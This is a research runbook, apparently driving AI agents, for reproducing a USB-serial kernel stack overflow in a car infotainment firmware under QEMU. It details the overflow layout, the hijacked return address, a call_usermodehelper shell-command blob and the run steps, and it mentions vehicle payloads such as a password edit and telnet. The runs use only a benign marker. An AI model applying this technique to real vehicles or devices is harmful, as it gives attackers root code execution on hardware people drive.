# USB-OVERFLOW-EMU runbook — T-EXPLOIT-1/2 (P1)

**Goal:** make the documented `usb_serial_probe()` stack overflow reproducible
in the emulator against the **shipped** kernel, via the QEMU device model
`usb-nac-overflow` (`emulator-rt/qemu-usb-overflow/`).

**Status (2026-11-27, vibe-cloud session):** ✅ **RUNTIME PASS** — see
`evidence/usb-overflow-emu/`. The device model was built into a from-source
QEMU 7.2 (cloud sandbox), the marker preset run via
`tools/usb_overflow_run.py`, and the shipped kernel executed the overflow:
`pl2303 3-1:1.0: PL-2303 hack...` → `NAC_USB_OVERFLOW_RAN` on the guest
console. Device-model bring-up fixes are in the committed source (gchar
signedness, config-pointer API, speed property). Reproduce on the owner Mac
with any QEMU ≥ 7 build containing the device.

## Mechanism (from the vendored research repo, verified offline)

- Missing upstream fix d979e9f9ecab in NXP 3.10.53: `usb_serial_probe()` stores
  one kernel pointer per bulk-IN endpoint into unbounded stack arrays. A fake
  PL2303 (067b:2303) interface declaring 26 bulk-IN endpoints overflows the
  frame: `bulk_in[17]` → saved `r4`, `bulk_in[25]` → saved `LR`. The probe
  returns through the hijacked LR into the 26th endpoint descriptor's word@4
  (`ldr pc,[r4,#0x180]`), which jumps into the trailing 252-byte `extra` blob;
  the blob builds argv/envp and calls
  `call_usermodehelper("/bin/sh", ["sh","-c",CMD], {NULL}, UMH_WAIT_PROC)`.
- PL2303 is chosen because its `.attach` rewrites `serial->private` before
  anything dereferences it, and the `num_bulk_out==0` "HORRIBLE HACK" path
  returns `-ENODEV` right after the endpoint loop — a clean return through
  the hijacked LR.

## Offline parity evidence (observed this session, static)

- Shipped rootfs `usbserial.ko` extracted from `rootfs-sd.img` with `debugfs`
  (SHA-256 `827f0d08faafb8345a89ed79705c9824d7f2d228bb7575879ae15fcaa69ce1c5`).
  `usb_serial_probe` at module offset `0xd0c`; disassembly matches the
  documented car module byte-for-byte: `push {r4..fp,lr}` at `0xd0c`,
  `sub sp,#0xac` at `0xd10`, the bulk-in store
  `add sb,sp,#0xa8; add r0,sb,fp,lsl#2; str r3,[r0,#-0x40]` at `0xed4`
  (= `sp+104+4i`, so saved `r4` at `sp+172` is slot 17 and saved `lr` slot 25),
  epilogue `add sp,#0xac; pop {r4..fp,pc}` at `0x1700`.
  Details: `evidence/usb-overflow-static/NOTES.md`.
- `pl2303.ko` present in the same rootfs dir (SHA-256
  `529eb48b88df2dfc138aa6db04d5c13a8c0f200473d8f25812d1aad29053b288`);
  `insmod` of both was verified Live in-guest earlier (notes/EMULATION.md).
- Kernel config (lab `car.config`): `CONFIG_USB_CHIPIDEA_HOST=y` (host
  controller driver built in), `CONFIG_USB_SERIAL=m`, so a device attach
  after `insmod usbserial.ko; insmod pl2303.ko` reaches the probe.
- Upstream QEMU (≥ 9.x, incl. the lane's 10.0.13 / Homebrew 11.1.3) models the
  i.MX6 chipidea USB controllers (`fsl-imx6.c` instantiates `usb0..usb3` →
  `usb-bus.0..3`), and `board-rt.dtb` has all four `usb@0218x000` nodes —
  the same machinery that already enumerates the lane's `usb-tablet` on
  `usb-bus.3`.
- Blob generator output validated by kernel-walker parity tests:
  `tests/test_usb_overflow_blob.py` (8 checks, green in host checks).

## Helper address (one open runtime question)

The blob calls an absolute address: `call_usermodehelper` =
`0x8003e7c0`, verified in the **car vmlinux** of this exact firmware build
(44.07.33.32_NAC-r0; the emulator boots the same zImage). The
`usbserial.ko` offset parity above is strong same-build evidence, but the
zImage↔vmlinux address equivalence in the emulator is **inference, not
runtime-verified**. Before any payload beyond the marker, the local agent
should confirm `0x8003e7c0` in the running guest (e.g. via
`/proc/kallsyms`/System.map of the shipped kernel, or a first
`lab-printk`-style benign probe). If it moved, regenerate with
`tools/gen_usb_overflow_blob.py --cmd` after fixing the helper constant.

## Runtime procedure (local agent, one QEMU through tools/qemu_gate.sh)

1. Build QEMU with the device (see
   `emulator-rt/qemu-usb-overflow/README.md`). Keep `snapshot=on`.
   *(Done in the cloud sandbox with Debian's qemu_7.2 orig tarball — build
   recipe in `evidence/usb-overflow-emu/NOTES.md`.)*
2. `python3 tools/gen_usb_overflow_blob.py marker /tmp/nac-ovf.bin`
   (marker CMD: `echo NAC_USB_OVERFLOW_RAN>/dev/console`).
3. Boot the diagnostic lane with the tablet off
   (`NAC_RT_NO_TABLET=1`, it occupies a port) and one extra arg:
   `-device usb-nac-overflow,blob=/tmp/nac-ovf.bin,bus=usb-bus.3`.
   If bus 3 doesn't enumerate, try `usb-bus.1/2/0` (host1..3/OTG per the dtb).
   A QMP `device_add` after boot also works (`attached` is settable), which
   avoids rebuilding the launch scripts.
4. In the guest: `insmod /lib/modules/<k>/kernel/drivers/usb/serial/usbserial.ko`
   then `pl2303.ko` (already proven Live). Watch dmesg + console.
5. **Pass:** `NAC_USB_OVERFLOW_RAN` appears on `/dev/console` (and, for the
   `umh-probe` preset, `/tmp/NAC_USB_OVERFLOW_RAN` exists), plus the usual
   pl2303 probe lines showing the 067b:2303 device binding. Capture:
   serial log + dmesg under `evidence/usb-overflow-emu/`, note QEMU version,
   bus used, and the exact commands.
6. **Fail/debug ladder:** device not on the bus (`lsusb`/`/proc/bus/usb` in
   guest) → QMP `info usb`/`x-query-usb`, try other bus numbers, check
   chipidea probe in dmesg; device enumerates but pl2303 doesn't bind → check
   `usbserial` module load order; overflow reached but no marker → helper
   address question above; use the `lab-printk`-style dump preset from the
   vendored `gen_blob.py` to trace.

## Safety / rules

- `vehicle_tested=false`, `installable=false`. This lane is QEMU-only and
  never claims on-car proof. QEMU through `tools/qemu_gate.sh`, one at a
  time, `snapshot=on`, nothing written to firmware images.
- Emulator presets only use the marker/touch/sleep commands. The car CMD
  presets (passwd edit, telnet, splash) stay in the vendored research repo and
  are out of scope for emulator runs unless the owner asks.
- Do not commit generated blobs or exploit output beyond the marker evidence;
  keep the device model in `emulator-rt/qemu-usb-overflow/` (emulator repo
  per GOALS §4).
